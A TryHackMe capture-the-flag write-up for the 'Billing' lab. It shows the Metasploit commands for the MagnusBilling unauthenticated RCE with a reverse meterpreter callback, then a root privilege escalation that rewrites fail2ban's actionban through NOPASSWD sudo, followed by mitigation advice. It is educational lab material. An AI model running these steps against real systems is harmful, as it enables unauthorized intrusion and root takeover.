# THM — Billing — Write-up

**Lab / Purpose:** TryHackMe — find initial access and escalate to root.  
**Author:** *Omar Sherbiny / 0xAstar*  
**Date:** *2025-09-27*

---

## Executive summary

We discovered and exploited an unauthenticated remote command execution (RCE) vulnerability in the MagnusBilling web application to obtain a low-privilege shell as user `asterisk`. Local enumeration revealed a `NOPASSWD` sudo privilege allowing `asterisk` to run `/usr/bin/fail2ban-client` as root. We abused Fail2Ban’s configuration interface to execute an arbitrary root command by changing the `actionban` for the `sshd` jail, triggered a ban of localhost, and consequently read the root flag.

This report documents the steps taken, commands used, important outputs, and recommended mitigations.

---

## 1 — Reconnaissance

**Nmap scan**

```bash
nmap -sC -sV -vv -oA billing machine-ip
```

**Findings**

- `22/tcp` — SSH open

- `80/tcp` — HTTP open

- Web application under `/mbilling` — page title indicated **MagnusBilling**.

[SCREENSHOT: nmap output or important lines]

---

## 2 — Initial access (unauthenticated RCE)

### 2.1 Discovery

Opening `http://machine-ip/mbilling` and viewing the source revealed a MagnusBilling application. Searching public exploit databases revealed a Metasploit module for an unauthenticated RCE affecting MagnusBilling:

- `exploit/linux/http/magnusbilling_unauth_rce_cve_2023_30258` (Rapid7/Metasploit)

Reference: [Rapid7 Metasploit module — magnusbilling_unauth_rce_cve_2023_30258](https://www.rapid7.com/db/modules/exploit/linux/http/magnusbilling_unauth_rce_cve_2023_30258/)

### 2.2 Exploitation (Metasploit)

I used the public Metasploit module to verify and exploit the RCE. Summary of the steps:

1. Start `msfconsole`.

2. Configure the module:

```text
use exploit/linux/http/magnusbilling_unauth_rce_cve_2023_30258
set RHOSTS <target_machine_ip> 
set LHOST <your_attacker_ip>
set LPORT 4444
set PAYLOAD php/meterpreter_reverse_tcp
set ExitOnSession false
exploit -j -z
```

3. Ensure `LHOST` is reachable from the target (fix handler binding if necessary).

**Result:** Meterpreter session (low-priv) as the `asterisk` user.

---

## 3 — Foothold & initial post-exploitation

From Meterpreter / shell, basic enumeration:

```bash
getuid            # meterpreter
sysinfo
whoami            # in shell: expected 'asterisk'
id
uname -a
cat /etc/os-release
```

Key findings:

- We had a shell as `asterisk`.

- The web app’s uploaded files and a number of suspicious `*.php` files appeared in the webroot (these were artifacts from exploitation attempts).

---

## 4 — Local enumeration that led to escalation

Run `sudo -l` as `asterisk` to list sudo rights:

```bash
sudo -l
```

**Relevant output:**

```
User asterisk may run the following commands on machine-ip:
    (ALL) NOPASSWD: /usr/bin/fail2ban-client
```

This indicates the `asterisk` account can run `fail2ban-client` as root **without a password** — a high-value escalation vector.

---

## 5 — Why `fail2ban-client` is exploitable

Fail2Ban’s client is a rate-limiting tool, and with a little bit of search we can find that there is an exploit that we can use to run commands as root [Fail2Ban – Linux Privilege Escalation]([Fail2Ban – Linux Privilege Escalation - Juggernaut-Sec](https://juggernaut-sec.com/fail2ban-lpe/#Exploiting_Fail2Ban_and_Getting_a_Root_Shell) As we follow the steps of this exploit, we will find that we don't have enough privilege to be able to edit `/etc/fail2ban/action.d/iptables-multiport.conf` and inject our command, so we have to find another way to get in.

**Action reconfiguration:** after searching for [fail2ban commands](https://bornoe.org/blog/2023/09/basic-fail2ban-commands/) we found that `fail2ban-client` exposes `set` commands to change a jail’s action definitions. If `asterisk` can run `fail2ban-client` as root, we can change `actionban` to an arbitrary command that will be executed as root when a ban is triggered.

## 6 — Exploitation (privilege escalation)

### 6.1 Restart Fail2Ban

We restarted the service to ensure a known baseline:

```bash
sudo /usr/bin/fail2ban-client restart
```

### 6.2 Inject a malicious action

We set the `actionban` of the `sshd` jail to a shell command that copies `/root/root.txt` to `/tmp` and makes it world-readable:

```bash
sudo /usr/bin/fail2ban-client set sshd action iptables-multiport \
 actionban "/bin/bash -c 'cat /root/root.txt > /tmp/root.txt && chmod 777 /tmp/root.txt'"
```

**Notes:** The command string is run as root when the ban action executes.

### 6.3 Trigger the ban (ban localhost)

Trigger the action by banning `127.0.0.1`:

```bash
sudo /usr/bin/fail2ban-client set sshd banip 127.0.0.1
```

This causes Fail2Ban to execute the `actionban` command configured earlier (as root), which writes the root flag to `/tmp/root.txt`.

### 6.4 Retrieve the flag

Read the resulting file:

```bash
cat /tmp/root.txt
```

---

## 8 — Detection & mitigation (recommendations)

**Immediate fixes (high priority)**

- Remove `NOPASSWD` entries for service accounts where possible. Avoid allowing service accounts to run admin tools via sudo without password.

- Restrict which users can run `fail2ban-client`. If some automation account legitimately needs it, restrict the exact allowed subcommands and/or wrap the tool in a secure, validated wrapper.

- Protect Fail2Ban configuration (action scripts) with strict file permissions, and alert on modifications to `/etc/fail2ban/` or action files.

**Additional hardening**

- Fix the initial web application RCE (input validation, patch the vulnerable MagnusBilling instance).

- Implement file integrity monitoring for critical config directories (e.g., `/etc`, `/var/www`) and alert on changes.

- Audit `sudo` configuration: remove unnecessary `NOPASSWD` entries and log sudo invocations.

- Apply network egress restrictions for service processes to limit reverse shell callbacks.

**Detection**

- Alert on unexpected use of `fail2ban-client set` commands, especially changes to `action*` settings.

- Alert on bans of internal addresses (such as 127.0.0.1) or unusual ban patterns.

- Monitor creation of unexpected files in `/tmp`, `/var/www`, or other sensitive directories.
